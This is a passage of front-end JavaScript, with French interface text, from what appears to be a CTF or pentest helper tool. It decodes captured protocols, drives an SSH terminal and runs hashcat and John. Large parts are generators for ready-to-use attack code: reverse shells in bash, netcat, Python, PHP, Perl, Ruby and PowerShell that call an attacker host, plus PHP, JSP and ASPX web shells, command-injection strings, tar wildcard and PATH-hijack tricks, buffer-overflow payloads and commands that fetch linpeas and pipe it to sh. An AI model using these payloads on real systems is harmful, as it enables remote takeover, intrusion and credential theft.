  const d = r.dns || {};
  if ((d.questions && d.questions.length) || (d.answers && d.answers.length)) {
    let inner = "";
    if (d.questions.length) inner += `<div class="proto-sub">Requêtes</div>`
      + table(["Nom", "Type"], d.questions.map(q => [code(q.name), esc(q.type)]));
    if (d.answers.length) inner += `<div class="proto-sub">Réponses</div>`
      + table(["Nom", "Type", "Donnée"], d.answers.map(a => [code(a.name), esc(a.type), code(a.data)]));
    sec(`DNS — ${d.questions.length} requête(s), ${d.answers.length} réponse(s)`, inner);
  }

  const h = r.http || {};
  if ((h.requests && h.requests.length) || (h.responses && h.responses.length)) {
    let inner = "";
    if (h.requests.length) inner += `<div class="proto-sub">Requêtes</div>`
      + table(["Méthode", "Hôte", "Chemin", "Auth / Cookie"],
        h.requests.map(q => [esc(q.method), esc(q.host), code(q.path),
          esc([q.auth, q.cookie].filter(Boolean).join(" · "))]));
    if (h.responses.length) inner += `<div class="proto-sub">Réponses</div>`
      + table(["Statut", "Serveur", "Type", "Set-Cookie"],
        h.responses.map(s => [esc(s.status), esc(s.server), esc(s.ctype), code(s.setcookie)]));
    sec(`HTTP — ${h.requests.length} requête(s)`, inner);
  }

  if (r.mail && r.mail.length) {
    sec(`E-mail — ${r.mail.length} session(s)`, r.mail.map(m =>
      `<div class="proto-item"><b>${esc(m.proto)}</b> <span class="muted">${esc(m["où"])}</span>`
      + (m.creds.length ? `<div>${m.creds.map(c => code(c)).join(" ")}</div>` : "")
      + (m.meta.length ? `<div class="muted">${m.meta.map(esc).join("<br>")}</div>` : "")
      + `</div>`).join(""));
  }

  if (r.irc && r.irc.length) {
    sec(`IRC — ${r.irc.reduce((n, x) => n + x.messages.length, 0)} ligne(s)`,
      r.irc.map(s => `<div class="proto-item"><span class="muted">${esc(s["où"])}</span>`
        + `<pre class="proto-pre">${s.messages.map(esc).join("\n")}</pre></div>`).join(""));
  }

  if (r.snmp && r.snmp.length) {
    sec(`SNMP — ${r.snmp.length} community`,
      table(["Version", "Community", "Où"],
        r.snmp.map(s => [esc(s.version), code(s.community), esc(s["où"])])));
  }

  if (r.tls && r.tls.length) {
    sec(`TLS — ${r.tls.length} nom(s) de serveur (SNI)`,
      table(["SNI", "Où"], r.tls.map(t => [code(t.sni), esc(t["où"])])));
  }

  if (r.ospf && r.ospf.packets && r.ospf.packets.length) {
    let inner = "";
    if (r.ospf.passwords && r.ospf.passwords.length)
      inner += `<p class="proto-hot">${ic("key-round")}Mot(s) de passe OSPF en clair : `
        + r.ospf.passwords.map(code).join(" ") + `</p>`;
    inner += table(["Type", "Router ID", "Zone", "Authentification", "Où"],
      r.ospf.packets.map(p => [esc(p.type), code(p.router_id), code(p.area),
        p.password !== undefined ? `<b>${esc(p.auth)}</b>`
          : (p.md5 ? `${esc(p.auth)} ${code(p.md5)}${p.netmd5 ? " " + sendJohnBtn(p.netmd5) : ""}` : esc(p.auth)),
        esc(p["où"])]));
    sec(`OSPF — ${r.ospf.packets.length} paquet(s)`, inner);
  }

  if (r.kerberos && r.kerberos.detected) {
    sec("Kerberos", `<ul class="proto-list">${r.kerberos.notes.map(n => `<li>${esc(n)}</li>`).join("")}</ul>`);
  }

  body.innerHTML = sections.length ? sections.join("")
    : `<p class="muted">Aucun de ces protocoles n'a été décodé. Utilise « Flux TCP » pour lire les échanges bruts.</p>`;
}

// Envoie une ligne de hash vers l'onglet Cracking (hashcat) et sélectionne le
// bon mode. hcInit est asynchrone : on attend que la liste des modes soit prête.
function sendHashToCracking(line, mode) {
  if (typeof switchTab === "function") switchTab("cracking");
  let tries = 0;
  (function apply() {
    const ta = $("#crack-hash"); const sel = $("#hc-mode");
    const ready = ta && sel && sel.options.length > 1;
    if (!ready) { if (tries++ < 40) return void setTimeout(apply, 60);
      if (ta) ta.value = line; showToast("Hash copié dans l'onglet Cracking.", 3000, "ok"); return; }
    ta.value = line;
    if ([...sel.options].some(o => o.value === String(mode))) sel.value = String(mode);
    if (typeof hcMaybeManual === "function") hcMaybeManual();
    ta.scrollIntoView({ behavior: "smooth", block: "center" });
    ta.classList.add("flash"); setTimeout(() => ta.classList.remove("flash"), 1200);
    showToast(`Hash prêt dans Cracking (mode -m ${mode}). Choisis une wordlist puis lance.`, 4500, "ok");
  })();
}

// Grille « un protocole par case » : chaque tuile ne lance que son décodeur.
$$("[data-proto]").forEach(btn => btn.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#network-file").value;
  if (!relpath) { alert("Choisis une capture."); return; }
  const out = $("#network-output");
  const which = btn.dataset.proto;
  out.textContent = "…";
  try {
    const params = { relpath };
    if (which !== "all") params.which = which;
    const r = await API.post(`${networkBase()}/protocols`, null, params);
    renderNetworkProtocols(r);
    out.textContent = "";
    $("#network-protocols").scrollIntoView({ behavior: "smooth", block: "nearest" });
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}));

// clic sur un flux listé -> réassemblage (index réel porté par le bouton)
$("#network-stream-list").addEventListener("click", (ev) => {
  const btn = ev.target.closest("button[data-stream-index]");
  if (!btn) return;
  followNetworkStream($("#network-file").value, +btn.dataset.streamIndex);
});

// ── Terminal SSH partagé (App - Script & App - Système) ────────────────
function makeSshTerminal(prefix) {
  const q = s => document.getElementById(`${prefix}-ssh-${s}`);
  const term = termAutoScroll(q("term"));
  if (!term) return;
  let ws = null, connected = false;
  const setStatus = (cls, txt) => { const el = q("status"); el.className = "status" + (cls ? " " + cls : ""); el.textContent = txt; };
  function append(text) {
    term.textContent += text;
    termFollow(term);
  }
  // terminal simple (pas de xterm.js) : on retire les séquences ANSI pour
  // garder un affichage lisible des invites et sorties.
  function stripAnsi(t) {
    return t.replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, "")
            .replace(/\x1b\][^\x07\x1b]*(\x07|\x1b\\)/g, "")
            .replace(/[\x00\x07\x08]/g, "").replace(/\r/g, "");
  }
  q("connect").addEventListener("click", () => {
    if (ws) { try { ws.close(); } catch { /* déjà fermé */ } }
    setStatus("", "connexion…");
    const proto = location.protocol === "https:" ? "wss" : "ws";
    ws = new WebSocket(`${proto}://${location.host}/api/ssh/ws`);
    ws.onopen = () => ws.send(JSON.stringify({ action: "connect", host: q("host").value.trim(), port: +q("port").value || 22, user: q("user").value.trim(), password: q("pass").value }));
    ws.onmessage = (ev) => {
      const m = JSON.parse(ev.data);
      if (m.type === "status") {
        connected = !!m.connected;
        if (m.connected) { setStatus("connected", `connecté ${m.host}:${m.port}`); append(`── connecté à ${m.host}:${m.port} ──\n`); }
        else { setStatus("error", "déconnecté"); append(`── déconnecté : ${m.reason || ""} ──\n`); }
      } else if (m.type === "recv") {
        append(stripAnsi(atob(m.data)));
      } else if (m.type === "error") {
        append(`[erreur] ${m.message}\n`);
      }
    };
    ws.onclose = () => { connected = false; setStatus("", "déconnecté"); };
  });
  q("close").addEventListener("click", () => { if (ws) { try { ws.send(JSON.stringify({ action: "close" })); } catch { /* */ } } });
  function send() {
    if (!ws || !connected) { append("── pas connecté ──\n"); return; }
    ws.send(JSON.stringify({ action: "data", data: q("cmd").value + "\n" }));
    q("cmd").value = "";
  }
  q("send").addEventListener("click", send);
  q("cmd").addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); send(); } });
}
makeSshTerminal("scr");
makeSshTerminal("sys");

// Exploit App - Script : détournement de PATH + astuces d'env.
$("#btn-scr-hijack")?.addEventListener("click", () => {
  const cmd = $("#scr-hijack-cmd").value.trim() || "ls";
  const dir = $("#scr-hijack-dir").value.trim() || "/tmp";
  const payload = $("#scr-hijack-payload").value.trim() || "/bin/sh";
  const bin = $("#scr-hijack-bin").value.trim() || "./vuln";
  $("#scr-hijack-out").textContent = [
    `cd ${dir}`,
    `cat > ${cmd} <<'EOF'`,
    `#!/bin/sh`,
    payload,
    `EOF`,
    `chmod +x ${cmd}`,
    `export PATH=${dir}:$PATH`,
    bin,
  ].join("\n");
});
const SCR_TIPS = {
  ifs: [
    "# IFS = séparateur de champs : utile si l'espace est filtré",
    "# ex: lire /etc/passwd sans espace",
    "IFS=,;cmd=$'cat,/etc/passwd';$cmd",
    "# ou passer un chemin avec / découpé via IFS=/",
  ].join("\n"),
  wildcard: [
    "# Injection par wildcard : le script fait `tar cf x.tar *` (ou chown/rsync)",
    "# dans un dossier où tu écris. Crée des fichiers dont le nom = une option.",
    "echo 'cat /flag' > run.sh; chmod +x run.sh",
    "touch -- '--checkpoint=1'",
    "touch -- '--checkpoint-action=exec=sh run.sh'",
    "# au prochain `tar cf ... *`, run.sh s'exécute",
  ].join("\n"),
  relative: [
    "# Le binaire appelle une commande/fichier sans chemin absolu.",
    "# Mets ta version en tête du PATH (voir le détournement de PATH ci-dessus),",
    "# ou lance-le depuis un dossier que tu contrôles :",
    "cd /tmp && echo 'cat /flag' > ./config && /chemin/vers/le/binaire",
  ].join("\n"),
};
$("#view-appscript")?.addEventListener("click", (ev) => {
  const btn = ev.target.closest("button.tile[data-scr]");
  if (!btn) return;
  $("#scr-tips-out").textContent = SCR_TIPS[btn.dataset.scr] || "";
});

// ── APP - SCRIPT (générateurs locaux, aucun appel serveur) ─────────────
function revShells(h, p) {
  return {
    bash: `bash -i >& /dev/tcp/${h}/${p} 0>&1`,
    sh: `sh -i >& /dev/tcp/${h}/${p} 0>&1`,
    nc: `nc ${h} ${p} -e /bin/sh`,
    "nc-mkfifo": `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${h} ${p} >/tmp/f`,
    python3: `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${h}",${p}));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/sh")'`,
    php: `php -r '$s=fsockopen("${h}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    perl: `perl -e 'use Socket;$i="${h}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'`,
    ruby: `ruby -rsocket -e'f=TCPSocket.open("${h}",${p}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
    powershell: `powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('${h}',${p});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=([text.encoding]::ASCII).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+'> ');$s.Write($sb,0,$sb.Length);$s.Flush()}"`,
  };
}
const TTY_CHEAT = [
  "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
  "# puis Ctrl-Z, puis sur ton poste :",
  "stty raw -echo; fg",
  "# (Entrée Entrée) puis :",
  "export TERM=xterm; export SHELL=/bin/bash",
  "# sans python :",
  "script -qc /bin/bash /dev/null",
].join("\n");
$("#btn-as-revshell")?.addEventListener("click", () => {
  const h = $("#as-lhost").value.trim() || "LHOST", p = $("#as-lport").value.trim() || "4444";
  $("#as-revshell-out").textContent = revShells(h, p)[$("#as-shell").value] + `\n\n# écoute de ton côté :\nnc -lvnp ${p}`;
});
$("#btn-as-cmdi")?.addEventListener("click", () => {
  const c = $("#as-cmd").value.trim() || "id";
  $("#as-cmdi-out").textContent = [
    `; ${c}`, `| ${c}`, `|| ${c}`, `& ${c}`, `&& ${c}`, `$(${c})`, "`" + c + "`",
    `%0a${c}`, `%0d%0a${c}`, `' ; ${c} ; '`, `" ; ${c} ; "`, `; ${c} #`,
    `# test aveugle (temps) :`, `| sleep 5`, `$(sleep 5)`,
  ].join("\n");
});
function webShell(kind, param) {
  if (kind === "jsp") return `<%@ page import="java.util.*,java.io.*"%><% if(request.getParameter("${param}")!=null){Process p=Runtime.getRuntime().exec(request.getParameter("${param}"));BufferedReader d=new BufferedReader(new InputStreamReader(p.getInputStream()));String l;while((l=d.readLine())!=null){out.println(l);}}%>`;
  if (kind === "aspx") return `<%@ Page Language="C#"%><%System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["${param}"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write(p.StandardOutput.ReadToEnd());%>`;
  return `<?php system($_REQUEST["${param}"]); ?>`;
}
$("#btn-as-webshell")?.addEventListener("click", () => {
  $("#as-webshell-out").textContent = webShell($("#as-webshell").value, $("#as-ws-param").value.trim() || "cmd")
    + `\n\n# appel : ?${$("#as-ws-param").value.trim() || "cmd"}=id`;
});
if ($("#as-tty")) $("#as-tty").textContent = TTY_CHEAT;

// ── APP - SYSTÈME (post-exploitation / privesc, commandes à copier) ────
function sysCmds(kind, lhost) {
  if (kind === "suid") return [
    "# binaires SUID :", "find / -perm -4000 -type f 2>/dev/null",
    "# SGID :", "find / -perm -2000 -type f 2>/dev/null",
    "# capabilities :", "getcap -r / 2>/dev/null",
    "# -> cherche chaque binaire sur https://gtfobins.github.io/",
  ].join("\n");
  if (kind === "download") {
    const t = lhost || "10.0.0.1:8000", port = (t.split(":")[1] || "8000");
    return [
      `# sur ton poste, dans le dossier des outils :`, `python3 -m http.server ${port}`, "",
      `curl http://${t}/linpeas.sh | sh`,
      `wget http://${t}/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && /tmp/lp.sh`,
      `wget http://${t}/pspy64 -O /tmp/pspy && chmod +x /tmp/pspy && /tmp/pspy`,
    ].join("\n");
  }
  if (kind === "spawn") return TTY_CHEAT;
  return [
    "id; sudo -l", "uname -a; cat /etc/os-release",
    "find / -perm -4000 -type f 2>/dev/null", "getcap -r / 2>/dev/null",
    "cat /etc/crontab; ls -la /etc/cron.*",
    "find / -writable -type d 2>/dev/null | grep -v '^/proc'",
    "ls -la /home/*; cat ~/.bash_history 2>/dev/null",
    "ps aux --forest | head -40", "ss -tulpn 2>/dev/null || netstat -tulpn",
    "cat /etc/passwd; ls -la /root 2>/dev/null",
  ].join("\n");
}
$("#view-appsysteme")?.addEventListener("click", (ev) => {
  const btn = ev.target.closest("button.tile[data-sys]");
  if (!btn) return;
  $("#sys-out").textContent = sysCmds(btn.dataset.sys, $("#sys-lhost").value.trim());
});

// ── APP - SYSTÈME : constructeur d'overflow + motif cyclique ───────────
function overflowBytesHex(valStr, le) {
  let s = valStr.trim().toLowerCase();
  let hex = s.startsWith("0x") ? s.slice(2) : (parseInt(s, 10) || 0).toString(16);
  if (hex.length % 2) hex = "0" + hex;
  let bytes = hex.match(/../g) || ["00"];        // ordre big-endian (poids fort d'abord)
  while (bytes.length < 4) bytes.unshift("00");   // au moins 4 octets
  return (le ? bytes.slice().reverse() : bytes);  // little-endian = inversé
}
$("#btn-sys-overflow")?.addEventListener("click", () => {
  const offset = Math.max(0, parseInt($("#sys-of-offset").value, 10) || 0);
  const padChar = ($("#sys-of-pad").value || "A")[0] || "A";
  const vraw = $("#sys-of-value").value.trim() || "0xdeadbeef";
  const bin = $("#sys-of-bin").value.trim() || "./vuln";
  const le = $("#sys-of-le").checked;
  const inter = $("#sys-of-interactive").checked;
  const esc = overflowBytesHex(vraw, le).map(b => "\\x" + b).join("");
  const pyExpr = `import sys;sys.stdout.buffer.write(b"${padChar}"*${offset} + b"${esc}")`;
  const py = `python3 -c '${pyExpr}'`;
  const run = inter ? `(${py}; cat) | ${bin}` : `${py} | ${bin}`;
  $("#sys-overflow-out").textContent = [
    `# ${offset} x '${padChar}' puis la valeur ${vraw} en ${le ? "little-endian" : "big-endian"}`,
    run,
    ``,
    `# sans python :`,
    `printf '${padChar.repeat(offset)}${esc}' | ${bin}`,
  ].join("\n");
});

function deBruijn(alphabet, n, length) {
  const k = alphabet.length;
  const a = new Array(k * n + 1).fill(0);
  const seq = [];
  (function db(t, p) {
    if (seq.length >= length) return;
    if (t > n) {
      if (n % p === 0) for (let j = 1; j <= p && seq.length < length; j++) seq.push(alphabet[a[j]]);
    } else {
      a[t] = a[t - p]; db(t + 1, p);
      for (let j = a[t - p] + 1; j < k && seq.length < length; j++) { a[t] = j; db(t + 1, t); }
    }
  })(1, 1);
  return seq.join("");
}
const CYC_ALPHA = "abcdefghijklmnopqrstuvwxyz";
function cyclic(length) { return deBruijn(CYC_ALPHA, 4, length); }
$("#btn-sys-cyclic")?.addEventListener("click", () => {
  const len = Math.min(400000, Math.max(1, parseInt($("#sys-cyc-len").value, 10) || 200));
  $("#sys-cyclic-out").textContent = cyclic(len);
});
$("#btn-sys-cyclic-find")?.addEventListener("click", () => {
  let v = $("#sys-cyc-find").value.trim();
  let sub = v;
  if (/^0x[0-9a-f]+$/i.test(v)) {          // valeur lue au crash : octets en little-endian -> ordre mémoire
    let h = v.slice(2); if (h.length % 2) h = "0" + h;
    sub = (h.match(/../g) || []).reverse().map(b => String.fromCharCode(parseInt(b, 16))).join("");
  }
  const pat = cyclic(100000);
  const idx = pat.indexOf(sub);
  $("#sys-cyclic-out").textContent = idx < 0
    ? `Introuvable dans le motif (vérifie la valeur / l'endianness). Sous-chaîne cherchée : ${JSON.stringify(sub)}`
    : `Offset = ${idx} octets avant d'atteindre la cible.\n(sous-chaîne ${JSON.stringify(sub)} trouvée à ${idx})`;
});

// ── CRACKING : hashcat « sans ligne de commande » ──────────────────────
const HC = {
  modes: [], attack: "0", pollTimer: null, offset: 0, jobId: null, running: false,
};
function hcToast(m) { showToast(escapeHtml(m), 3500, "fail"); }

const MASK_PRESETS = [
  { label: "4 chiffres", mask: "?d?d?d?d" },
  { label: "6 chiffres", mask: "?d?d?d?d?d?d" },
  { label: "8 chiffres", mask: "?d?d?d?d?d?d?d?d" },
  { label: "6 minuscules", mask: "?l?l?l?l?l?l" },
  { label: "6 alphanum.", mask: "?l?d?l?d?l?d" },
  { label: "8 tout (lent)", mask: "?a?a?a?a?a?a?a?a" },
  { label: "Maj + 5 min + 2 chiffres", mask: "?u?l?l?l?l?l?d?d" },
];
const MASK_LEGEND = {
  "?l": "a-z", "?u": "A-Z", "?d": "0-9", "?s": "symboles", "?a": "tout (?l?u?d?s)", "?h": "0-9a-f",
};

async function hcInit() {
  if (HC._inited) return;
  HC._inited = true;
  // disponibilité + devices
  try {
    const av = await API.get("/api/hashcat/available");
    if (!av.available) {
      const w = $("#hc-unavailable");
      if (w) { w.style.display = ""; w.textContent = av.hint || "hashcat non installé."; }
    } else {
      const info = $("#hc-device-info");
      if (info) {
        const gpu = av.has_gpu ? "GPU détecté" : "CPU seulement (plus lent)";
        info.textContent = `${(av.version || "hashcat").split("\n")[0]} — ${gpu}`;
      }
      if (av.needs_force) { const f = $("#hc-force"); if (f) f.checked = true; }
    }
  } catch (e) { /* le backend répond toujours 200 ici */ }
  // modes
  try {
    const r = await API.get("/api/hashcat/modes");
    HC.modes = r.modes || [];
    hcFillModes(HC.modes);
  } catch (e) {}
  // wordlists
  try {
    const r = await API.get("/api/hashcat/wordlists");
    const sel = $("#hc-wordlist");
    if (sel) {
      sel.innerHTML = "";
      if (!r.wordlists.length) {
        sel.innerHTML = '<option value="">aucune wordlist trouvée (installe rockyou.txt / SecLists)</option>';
      } else {
        for (const w of r.wordlists) {
          const o = document.createElement("option");
          o.value = w.path;
          o.textContent = w.label + (w.size ? ` (${fmtSize(w.size)})` : "");
          sel.appendChild(o);
        }
      }
    }
  } catch (e) {}
  // règles
  try {
    const r = await API.get("/api/hashcat/rules");
    const sel = $("#hc-rules");
    if (sel) {
      sel.innerHTML = "";
      if (!r.rules.length) {
        sel.innerHTML = '<option value="">aucun fichier de règles trouvé</option>';
      } else {
        for (const rule of r.rules) {
          const o = document.createElement("option");
          o.value = rule.path; o.textContent = rule.name;
          sel.appendChild(o);
        }
      }
    }
  } catch (e) {}
  // presets de masque
  const pp = $("#hc-mask-presets");
  if (pp) {
    pp.innerHTML = "";
    for (const p of MASK_PRESETS) {
      const b = document.createElement("button");
      b.type = "button"; b.className = "chip"; b.textContent = p.label;
      b.addEventListener("click", () => { $("#hc-mask").value = p.mask; hcUpdateMaskLegend(); });
      pp.appendChild(b);
    }
  }
  hcUpdateMaskLegend();
  hcSelectAttack(HC.attack);
  hcMaybeManual();
}

function hcFillModes(modes, highlightModes = []) {
  const sel = $("#hc-mode");
  if (!sel) return;
  sel.innerHTML = "";
  const hi = new Set(highlightModes);
  const ordered = [...modes.filter(m => hi.has(m.mode)), ...modes.filter(m => !hi.has(m.mode))];
  for (const m of ordered) {
    const o = document.createElement("option");
    o.value = m.mode;
    o.textContent = (hi.has(m.mode) ? "★ " : "") + `-m ${m.mode} — ${m.name}`;
    sel.appendChild(o);
  }
}

function hcUpdateMaskLegend() {
  const inp = $("#hc-mask"); const leg = $("#hc-mask-legend");
  if (!inp || !leg) return;
  const used = (inp.value.match(/\?[ludsahHb]/g) || []);
  const uniq = [...new Set(used)];
  leg.textContent = uniq.length ? uniq.map(t => `${t} = ${MASK_LEGEND[t] || "?"}`).join("   ")
                                : "?l=a-z  ?u=A-Z  ?d=0-9  ?s=symboles  ?a=tout";
}

function hcSelectAttack(attack) {
  HC.attack = attack;
  $$("#hc-attacks .hc-attack").forEach(b => b.classList.toggle("active", b.dataset.attack === attack));
  // quelles options afficher
  const show = { wordlist: false, rules: false, mask: false };
  if (attack === "0") show.wordlist = true;
  else if (attack === "rules") { show.wordlist = true; show.rules = true; }
  else if (attack === "3") show.mask = true;
  else if (attack === "6") { show.wordlist = true; show.mask = true; }
  $$(".hc-opt").forEach(el => { el.style.display = show[el.dataset.for] ? "" : "none"; });
}

$("#btn-crack-hashid")?.addEventListener("click", async (ev) => {
  const btn = ev.currentTarget;
  const h = $("#crack-hash").value.trim();
  if (!h) { hcToast("Colle d'abord un hash."); return; }
  btn.disabled = true; btn.textContent = "Identification…";
  try {
    const r = await API.post("/api/hashcat/identify", { hash_value: h });
    const box = $("#hc-candidates");
    box.innerHTML = "";
    const cands = r.candidates || [];
    if (!cands.length) {
      box.style.display = "";
      box.innerHTML = `<span class="muted">${escapeHtml(r.note || "Type non reconnu — choisis le mode à la main.")}</span>`;
    } else {
      box.style.display = "";
      const lbl = document.createElement("span");
      lbl.className = "muted"; lbl.textContent = "Probable :"; lbl.style.alignSelf = "center";
      box.appendChild(lbl);
      for (const c of cands) {
        const b = document.createElement("button");
        b.type = "button"; b.className = "chip"; b.textContent = `${c.name} (-m ${c.mode})`;
        b.addEventListener("click", () => { $("#hc-mode").value = c.mode; hcMaybeManual(); $$("#hc-candidates .chip").forEach(x => x.classList.remove("active")); b.classList.add("active"); });
        box.appendChild(b);
      }
      // surligne + sélectionne le 1er candidat
      hcFillModes(HC.modes, cands.map(c => c.mode));
      $("#hc-mode").value = cands[0].mode; hcMaybeManual();
      box.querySelectorAll(".chip")[0]?.classList.add("active");
    }
  } catch (e) { hcToast("Erreur : " + e.message); }
  finally { btn.disabled = false; btn.textContent = "Identifier le type"; }
});

function hcMaybeManual() {
  const sel = $("#hc-mode"); const man = $("#hc-mode-manual");
  if (!sel || !man) return;
  man.style.display = sel.value === "99999" ? "" : "none";
}

function hcSetStatusPill(status) {
  const pill = $("#hc-live-status");
  if (!pill) return;
  const map = { running: ["en cours…", "run"], done: ["terminé", "done"],
                canceled: ["arrêté", "cancel"], error: ["erreur", "err"] };
  const [txt, cls] = map[status] || [status, ""];
  pill.textContent = txt;
  pill.className = "hc-status-pill " + cls;
}

function hcRenderProgress(snap) {
  const p = snap.progress || {};
  const fill = $("#hc-bar-fill");
  if (fill) fill.style.width = (p.percent || 0) + "%";
  const stats = $("#hc-stats");
  if (stats) {
    const parts = [];
    parts.push(`<span><b>${(p.percent || 0).toFixed(1)}%</b></span>`);
    if (p.speed) parts.push(`<span>${fmtSpeed(p.speed)}</span>`);
    if (p.eta_seconds != null) parts.push(`<span>reste ~${fmtDuration(p.eta_seconds)}</span>`);
    parts.push(`<span>écoulé ${fmtDuration(Math.round(snap.elapsed || 0))}</span>`);
    if (p.done && p.total) parts.push(`<span class="muted">${p.done.toLocaleString()} / ${p.total.toLocaleString()}</span>`);
    stats.innerHTML = parts.join("");
  }
}

function fmtSpeed(hs) {
  if (hs >= 1e9) return (hs / 1e9).toFixed(2) + " GH/s";
  if (hs >= 1e6) return (hs / 1e6).toFixed(2) + " MH/s";
  if (hs >= 1e3) return (hs / 1e3).toFixed(2) + " kH/s";
  return hs + " H/s";
}
function fmtDuration(s) {
  if (s == null) return "?";
  if (s < 60) return s + "s";
  if (s < 3600) return Math.floor(s / 60) + "m" + String(s % 60).padStart(2, "0");
  if (s < 86400) return Math.floor(s / 3600) + "h" + String(Math.floor((s % 3600) / 60)).padStart(2, "0");
  const d = Math.floor(s / 86400); return d + "j" + Math.floor((s % 86400) / 3600) + "h";
}

function hcStopPolling() {
  if (HC.pollTimer) { clearInterval(HC.pollTimer); HC.pollTimer = null; }
}

function hcFinish(snap) {
  HC.running = false;
  hcStopPolling();
  hcSetStatusPill(snap.status);
  $("#btn-hc-start").disabled = false;
  $("#btn-hc-cancel").style.display = "none";
  const res = $("#hc-result");
  const r = snap.result || {};
  res.style.display = "";
  if (r.found) {
    res.className = "hc-result ok";
    const plains = (r.cracked || []).map(c => `<code>${escapeHtml(c.plain)}</code>`).join(", ");
    res.innerHTML = `<div class="hc-result-title">✓ Trouvé</div><div>${plains || escapeHtml(r.verdict || "")}</div>`;
  } else {
    res.className = "hc-result ko";
    res.innerHTML = `<div class="hc-result-title">${snap.status === "canceled" ? "Arrêté" : "Rien trouvé"}</div><div class="muted">${escapeHtml(r.verdict || "Terminé.")}</div>`;
  }
}

async function hcPoll() {
  if (!HC.jobId) return;
  try {
    const snap = await API.get(`/api/jobs/${HC.jobId}`, { offset: HC.offset });
    HC.offset = snap.offset;
    if (snap.lines && snap.lines.length) {
      const log = termAutoScroll($("#hc-log"));
      if (log) { log.textContent += snap.lines.join("\n") + "\n"; $("#hc-log-wrap").style.display = ""; termFollow(log); }
    }
    hcRenderProgress(snap);
    if (snap.status !== "running") hcFinish(snap);
  } catch (e) {
    hcStopPolling(); HC.running = false;
    $("#btn-hc-start").disabled = false;
    hcToast("Suivi interrompu : " + e.message);
  }
}

$("#hc-mode")?.addEventListener("change", hcMaybeManual);
$("#hc-mask")?.addEventListener("input", hcUpdateMaskLegend);
$$("#hc-attacks .hc-attack").forEach(b => b.addEventListener("click", () => hcSelectAttack(b.dataset.attack)));

$("#btn-hc-start")?.addEventListener("click", async () => {
  const hashes = $("#crack-hash").value.trim();
  if (!hashes) { hcToast("Colle un hash."); return; }
  let mode = $("#hc-mode").value;
  if (mode === "99999") mode = $("#hc-mode-manual").value.trim();
  if (!mode) { hcToast("Choisis le type de hash (ou identifie-le)."); return; }

  const attack = HC.attack === "rules" ? "0" : HC.attack;
  const body = {
    hashes, mode, attack,
    optimized: $("#hc-optimized").checked,
    force: $("#hc-force").checked,
  };
  if (HC.attack === "0" || HC.attack === "rules" || HC.attack === "6") body.wordlist = $("#hc-wordlist").value || null;
  if (HC.attack === "rules") body.rules = $("#hc-rules").value || null;
  if (HC.attack === "3" || HC.attack === "6") {
    body.mask = $("#hc-mask").value.trim();
    body.increment = $("#hc-increment").checked;
  }

  // reset UI
  HC.offset = 0; HC.running = true;
  $("#hc-log").textContent = ""; $("#hc-log-wrap").style.display = "none";
  $("#hc-result").style.display = "none";
  $("#hc-live").style.display = ""; $("#hc-bar-fill").style.width = "0%";
  $("#hc-stats").innerHTML = "démarrage…";
  hcSetStatusPill("running");
  $("#btn-hc-start").disabled = true;
  $("#btn-hc-cancel").style.display = "";

  try {
    const r = await API.post("/api/hashcat/start", body);
    HC.jobId = r.job_id;
    $("#hc-live-label").textContent = r.label || "";
    hcStopPolling();
    HC.pollTimer = setInterval(hcPoll, 1500);
    hcPoll();
  } catch (e) {
    HC.running = false;
    $("#btn-hc-start").disabled = false;
    $("#btn-hc-cancel").style.display = "none";
    $("#hc-live").style.display = "none";
    hcToast("Erreur : " + e.message);
  }
});

$("#btn-hc-cancel")?.addEventListener("click", async () => {
  if (!HC.jobId) return;
  try { await API.post(`/api/jobs/${HC.jobId}/cancel`); } catch (e) {}
});

// ── John the Ripper : formats que hashcat ne fait pas d'un simple « -m »
// (préfixés $1$/$2y$…, et réseau net-md5 pour OSPF/BGP/RIP MD5). John
// auto-détecte, donc pas de mode à choisir. Appel bloquant (wordlist).
$("#btn-john-crack")?.addEventListener("click", async () => {
  const raw = $("#crack-hash").value.trim();
  if (!raw) { hcToast("Colle un hash (ou envoie-en un depuis un autre onglet)."); return; }
  // John casse un hash à la fois : on prend la première ligne non vide.
  const hash = raw.split("\n").map(s => s.trim()).find(Boolean);
  const wl = $("#hc-wordlist")?.value || null;
  const info = $("#hc-john-info");
  const out = $("#hc-john-result");
  info.textContent = "John tourne… (jusqu'à ~2 min sur la wordlist)";
  out.style.display = "none";
  try {
    const r = await API.post("/api/crypto/crack", { hash_value: hash, wordlist: wl });
    const txt = (r.stdout || "").trim();
    const cracked = txt && !/0 password hash|No password hashes/i.test(txt);
    out.className = "hc-result " + (cracked ? "found" : "");
    out.style.display = "";
    out.innerHTML = cracked
      ? `${ic("key-round")}<b>Cassé par ${escapeHtml(r.tool || "john")}${r.format_used ? " (" + escapeHtml(r.format_used) + ")" : ""}</b><pre class="output">${escapeHtml(txt)}</pre>`
      : `<span class="muted">Rien trouvé avec cette wordlist (${escapeHtml(r.tool || "john")}${r.format_used ? ", format " + escapeHtml(r.format_used) : ""}). Essaie une autre liste, ou des règles via hashcat si le format le permet.</span>`;
    info.textContent = "";
  } catch (e) {
    info.textContent = "";
    out.className = "hc-result"; out.style.display = "";
    out.innerHTML = `<span class="muted">Erreur : ${escapeHtml(e.message)}</span>`;
  }
});

